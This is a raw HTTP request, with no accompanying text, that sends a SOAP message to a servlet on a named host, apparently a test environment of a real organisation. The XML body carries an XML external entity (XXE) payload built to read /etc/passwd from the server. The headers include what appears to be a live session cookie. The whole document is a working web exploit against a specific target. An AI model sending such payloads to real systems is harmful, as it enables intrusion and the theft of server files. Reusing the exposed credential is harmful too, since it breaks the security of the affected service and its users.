POST /servlet/imomsg_servlet/ HTTP/1.1
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0;)
Content-Type: text/xml
Accept: text/xml
Cookie: Auth=QkQ0LjAAAAAD+AwIrBDF+cVEusVXYSrPMzO6vjuv4B8kLLqGe3wJtXlwVpRSXOw/15wYW4KLkB89WVRk3foZaUIVexlDBQFMvV4KLR70oeMNbRXSxoDVtrJk9IDy1ZtRW6LQmrBe01Z5QxsoL3Ng4+6z/JyiZtLSs5SSPWSHxPmBfagEANCtjKY6cPmYCyCIUR5d9SIIwjEERw==;Path=/;secure
SOAPAction: ""
Host: secure-passport-uat-ny.ms.com
Content-Length: 245
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <QueryProfileRequest>
      <Note>&xxe;</Note>
    </QueryProfileRequest>
  </s:Body>
</s:Envelope>


secure-passport-uat-ny.ms.com